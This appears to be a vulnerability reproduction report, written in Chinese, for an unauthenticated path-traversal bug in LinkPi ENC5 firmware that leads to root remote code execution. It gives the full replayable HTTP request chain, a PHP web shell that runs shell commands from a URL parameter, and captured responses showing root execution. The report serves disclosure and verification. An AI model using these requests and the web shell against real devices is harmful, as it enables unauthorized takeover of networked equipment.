# VULN-relay-updaterecordfilesname-traversal-rce —— LinkPi ENC5 20260930 未认证路径穿越（`/link/relay.php` → `Root::updateRecordFilesName` 任意目录移动进 webroot，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HiSilicon HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮自审（对 `/link/relay.php` 可派发的 `Link\Ctx\*` 其余方法逐个复核，
  重点看 `Root` 的存储文件操作与 `resolveUsbPath()` 校验的覆盖情况）
- 漏洞组件：`/link/webflex/link/relay.php`（未认证反射派发器）+ `Link\Ctx\Root::updateRecordFilesName()`
  （`/link/webflex/link/ctx/root.php` 第 68–113 行）
- 根因：**路径穿越（CWE-22）**。`updateRecordFilesName()` 直接把请求里的 `lastName`/`newName`
  拼接进 `/root/usb/`：
  ```php
  $oldPath = '/root/usb/' . $lastName;
  $newPath = '/root/usb/' . $newName;
  if (!is_dir($oldPath)) ...
  if (!rename($oldPath, $newPath)) ...
  ```
  同文件的其它存储方法（`listStorageFiles` / `delStorageFile` / `renameStorageFile` /
  `copyStorageFile` / `moveStorageFile` / `createStorageFolder`）都走 `resolveUsbPath()`，
  会拒绝 `..`；唯独 `updateRecordFilesName()` 没有做任何校验，于是 `rename()` 可以把
  `/root/usb/` 下的一个目录移动到文件系统任意位置（PHP 以 root 运行）。
- 利用链（三步，全部未认证）：
  1. `POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/<dir>`；
  2. `POST /link/upd/uploadStorage.php` 上传 `<dir>/x.php`（该接口自身把路径限制在
     `/root/usb` 并拒绝 `..`，`/usb/*.php` 不会被 php 执行 → 单独无害）；
  3. `POST /link/relay.php` → `root/updateRecordFilesName`
     `{"lastName":"<dir>","newName":"../../link/webflex/<dir>"}` 把目录
     `rename()` 进 webroot `/link/webflex/<dir>`；
  4. `GET /<dir>/x.php?c=id` → 上传的 PHP 以 root 执行。
- 可观察现象（对照 → 触发）：
  - 对照 1：`GET /dashboard.php` → **302** `/login.php`（页面级会话门存在）
  - 对照 2：触发前 `GET /<dir>/x.php` → **404**
  - 布置后对照：`GET /usb/<dir>/x.php` → **404**（`/usb/*.php` 命中 `location ~\.php$`，
    以 `/link/webflex` 为 root 找不到文件 → 不可执行）
  - 触发：`updateRecordFilesName` `newName=../../link/webflex/<dir>` → **200**
    `{"status":"success","msg":"重命名成功"}`
  - 读回：`GET /<dir>/x.php?c=id` → **200**，`UPREN_<nonce>_<rand>|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)`
  - 印证：移动后 `/usb/` 列表不再含 `<dir>`（是移动而非复制）
- 证据（本目录）：
  - `evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap` —— 本次真实抓包（sha256/帧数见 `evidence/SHA256SUMS` 与 `MANIFEST.json`）
  - `poc/VULN-relay-updaterecordfilesname-traversal-rce.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- 估计严重度：CWE-22 + CWE-434（任意目录移动 → webroot 落 PHP，root 执行），CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界

- 需要的配置：**无**。`/root/usb` 目录存在（镜像内存在，出厂即 `/files/`、`/usb/` 的 alias 目标；
  无 U 盘时 `is_dir('/root/usb')` 仍为真）。
- 触发条件：能访问 Web 端口 80。
- 不需要：不需要会话、Digest 或任何凭据。
- 与已交付条目的关系（根因独立性说明）：
  - `CVE-2026-155911` 是 `Root::delResFile()` 的 `exec('rm /link/res/' . $param)` **命令注入**；
  - `VULN-relay-saveconfigfile-filewrite-rce` 是 `Conf::saveConfigFile()` 的
    `file_put_contents('/link/'.$path, $data)` **任意文件直写**；
  - `VULN-uploadres-traversal-rce` / `VULN-uploadpatch-tar-symlink-rce` 是上传接口的穿越/符号链接；
  - 本条是 `Root::updateRecordFilesName()` 的**目录重命名/移动穿越**（`rename()`，非写文件、
    非 exec），且该函数正是 `Root` 里唯一漏掉 `resolveUsbPath()` 校验的方法——属于独立根因。
  - 辅助步骤 `createStorageFolder` / `uploadStorage.php` 本身不越界（`uploadStorage` 拒绝 `..`、
    `/usb/*.php` 不执行），本条漏洞点是第 3 步的 `updateRecordFilesName`。
- 明确不覆盖：真机有 U 盘/多分区时的挂载点差异；`Root::updateRecordFilesName` 对
  `newName` 落在 `/root/usb` 外但非 webroot 的其它后果（例如移动 `/link/config`→DoS）未逐一实测。

## 3. 复现环境

- **固件**：`rootfs-enc5-20260930.zip`，sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
  解包 rootfs 的 `/link/webflex/link/relay.php`、`/link/webflex/link/ctx/root.php`、
  `/link/webflex/link/upd/uploadStorage.php` 为 20260930 原样文件。
- **镜像**：`linkpi-enc5:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag），
  digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；
  `docker run -itdP --name linkpi_enc5_20260930_webphp <image>`（仅发布 80/tcp）；
  容器内 `nginx/1.22.1`、`PHP/8.0.28`、php-fpm `-R`（root）。
- 相关源码（固件原始，未修改）：
  - `link/ctx/root.php` `updateRecordFilesName($param)`：`$newPath='/root/usb/'.$param["newName"]`
    后直接 `rename($oldPath,$newPath)`，无 `..` 过滤；
  - `link/ctx/root.php` `resolveUsbPath($rel)`：`if ($rel !== '' && strpos($rel,'..') !== false) return false;`
    （其它方法都用它，唯独 `updateRecordFilesName` 没用）；
  - `link/relay.php`：`$class_name="Link\\Ctx\\".$class_name; $func->invokeArgs($class->newInstance(), [$param['data']]);`
  - `link/upd/uploadStorage.php`：`$path` 拒绝 `..`、`$name = basename($file['name'])`、目标 `/root/usb/$path/$name`。

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930_webphp <image>
PORT=$(docker port linkpi_enc5_20260930_webphp 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-updaterecordfilesname-traversal-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-updaterecordfilesname-traversal-rce \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的请求（均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 角色 | 实测结果 |
|---|---|---|---|
| 1 | `GET /dashboard.php` | 对照 | 302 `/login.php` |
| 2 | `GET /<dir>/x.php` | 对照 | 404（触发前不存在） |
| 3 | `POST /link/relay.php` `root/createStorageFolder {"dir":"","name":"<dir>"}` | 布置 | 200 `创建成功` |
| 4 | `POST /link/upd/uploadStorage.php`（multipart `path=<dir>`, `file=x.php`） | 布置 | 200 `上传成功` |
| 5 | `GET /usb/<dir>/x.php?c=id` | 对照 | 404（不越界前不可执行） |
| 6 | `POST /link/relay.php` `root/updateRecordFilesName {"lastName":"<dir>","newName":"../../link/webflex/<dir>"}` | 触发 | 200 `重命名成功` |
| 7 | `GET /<dir>/x.php?c=id` | 读回 | 200 `UPREN_<nonce>_<rand>|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)` |
| 8 | `GET /usb/` | 验证 | 200 不含 `<dir>`（已移动） |

上传的 PHP（PoC 内置）：
`<?php echo "UPREN_<nonce>_<rand>|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|"; system($_GET["c"] ?? "id"); ?>`

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-630d2a28d6ad9c162f76af41
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=1305733cf2196e7954e92ecf37b611a2; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /upr_<hex>/x.php` → 404

```http
GET /upr_3e0b1524/x.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-630d2a28d6ad9c162f76af41
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：准备：`POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/upr_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-630d2a28d6ad9c162f76af41
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "upr_3e0b1524"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=19c6e8d0ed49e738b965f7af9c0e0da1; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：上传：未认证 `POST /link/upd/uploadStorage.php`（multipart，写 `x.php` 到该目录；body 完整）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 435
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----lptrav2e87d77da00045f0867c5822b3833bb6
X-Repro-Nonce: RV-630d2a28d6ad9c162f76af41
Connection: close

------lptrav2e87d77da00045f0867c5822b3833bb6
Content-Disposition: form-data; name="path"

upr_3e0b1524
------lptrav2e87d77da00045f0867c5822b3833bb6
Content-Disposition: form-data; name="file"; filename="x.php"
Content-Type: application/octet-stream

<?php echo "UPREN_RV_630d2a28d6ad9c162f76af41_3e0b1524|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|"; system($_GET["c"] ?? "id"); ?>
------lptrav2e87d77da00045f0867c5822b3833bb6--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=8a35980c0d2e0eb8e91d5e95bc16be2d; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 5 步：对照：重命名前 `GET /usb/upr_<hex>/x.php?c=id` → 404（录制目录还在 /root/usb 下，不在 webflex 里）

```http
GET /usb/upr_3e0b1524/x.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-630d2a28d6ad9c162f76af41
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 6 步：路径穿越重命名：`POST /link/relay.php` → `root/updateRecordFilesName`，`newName=../../link/webflex/upr_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 121
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-630d2a28d6ad9c162f76af41
Connection: close

{"url": "root/updateRecordFilesName", "data": {"lastName": "upr_3e0b1524", "newName": "../../link/webflex/upr_3e0b1524"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=647fcf1d442574f2958df2bee26933fd; path=/

{
    "data": "",
    "status": "success",
    "msg": "重命名成功"
}
```

### 第 7 步：读回：`GET /upr_<hex>/x.php?c=id` → 200，`uid=0(root)`

```http
GET /upr_3e0b1524/x.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-630d2a28d6ad9c162f76af41
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

UPREN_RV_630d2a28d6ad9c162f76af41_3e0b1524|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap`
- 帧数：**90**；sha256：`7e66074c5ddb1a7b681e382354ad2273d4e967088de4bf1d7bb74c9780ff2588`
- 本次运行 nonce：`RV-630d2a28d6ad9c162f76af41`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **7** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57343`（宿主发布端口）；时间窗 2026-12-20T02:14:33Z – 2026-12-20T02:14:34Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：7 个 HTTP 请求、7 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 17 `GET /upr_3e0b1524/x.php` → 帧 19 (**404**)
  - 帧 30 `POST /link/relay.php` → 帧 33 (**200**)
  - 帧 44 `POST /link/upd/uploadStorage.php` → 帧 47 (**200**)
  - 帧 57 `GET /usb/upr_3e0b1524/x.php?c=id` → 帧 59 (**404**)
  - 帧 70 `POST /link/relay.php` → 帧 73 (**200**)
  - 帧 83 `GET /upr_3e0b1524/x.php?c=id` → 帧 85 (**200**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 19（stream 1）→ HTTP **404**，body: `File not found.`
- 帧 33（stream 2）→ HTTP **200**，body: `{ "data": "", "status": "success", "msg": "创建成功" }`
- 帧 47（stream 3）→ HTTP **200**，body: `{ "data": "", "status": "success", "msg": "上传成功" }`
- 帧 59（stream 4）→ HTTP **404**，body: `File not found.`
- 帧 73（stream 5）→ HTTP **200**，body: `{ "data": "", "status": "success", "msg": "重命名成功" }`
- 帧 85（stream 6）→ HTTP **200**，body: `UPREN_RV_630d2a28d6ad9c162f76af41_3e0b1524|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)`

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /upr_3e0b1524/x.php?c=id -> 'UPREN_RV_630d2a28d6ad9c162f76af41_3e0b1524|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /<dir>/x.php` | 404 | 404 |
| 对照 3 | `GET /usb/<dir>/x.php`（上传后、移动前） | 404 不可执行 | 404 |
| 触发 | `updateRecordFilesName` newName=`../../link/webflex/<dir>` | 200 success | 200 `重命名成功` |
| 读回 | `GET /<dir>/x.php?c=id` | 200 + root + 非回环来源 | 200 全部命中 |
| 验证 | `GET /usb/` | 不含 `<dir>` | `[]` |

全部 8 项检查在 PoC 中均为 `[PASS]`，末行 `REPRO_VERDICT: PASS`。

## 7. 没测 / 未成功的部分（如实边界）

- 未测 `lastName`/`newName` 的其它落点（如把 `/link/webflex` 整目录改名造成的 DoS）——超出复现需要。
- 未测真机插 U 盘后 `updateRecordFilesName` 的 `scandir` 后续重命名逻辑对录像文件的影响
  （实验室 `/root/usb` 为空）。
- 未发现 `uploadStorage.php` 自身可越界（`..` 被拒、`basename` 限制文件名）——它在本链中只是
  把 PHP 放进 `/root/usb`，真正越界的是 `updateRecordFilesName`。
- 同面其它 `Root`/`Conf` 方法里的 `exec()` 拼接（`changeFacType`、`setColorMode`、`delRecordFile`、
  `setInputEdidConf`、`Conf::updateTimezoneConf`、`Conf::setFlipValue` 等）与 `CVE-2026-155911`
  属同根因（未认证 relay 派发 + `exec` 未转义），按规则只在边界记录，不重复出条目。
- 不覆盖：ENC1v2/ENC1v3、其它固件 build。

## 8. 参考

- 固件 `/link/webflex/link/relay.php`、`/link/webflex/link/ctx/root.php`、
  `/link/webflex/link/upd/uploadStorage.php`（20260930 原样）
- 已交付：本报告 §3、`REPORT-VULN-relay-saveconfigfile-filewrite-rce.md`、
  `REPORT-VULN-uploadres-traversal-rce.md`、`REPORT-VULN-uploadpatch-tar-symlink-rce.md`
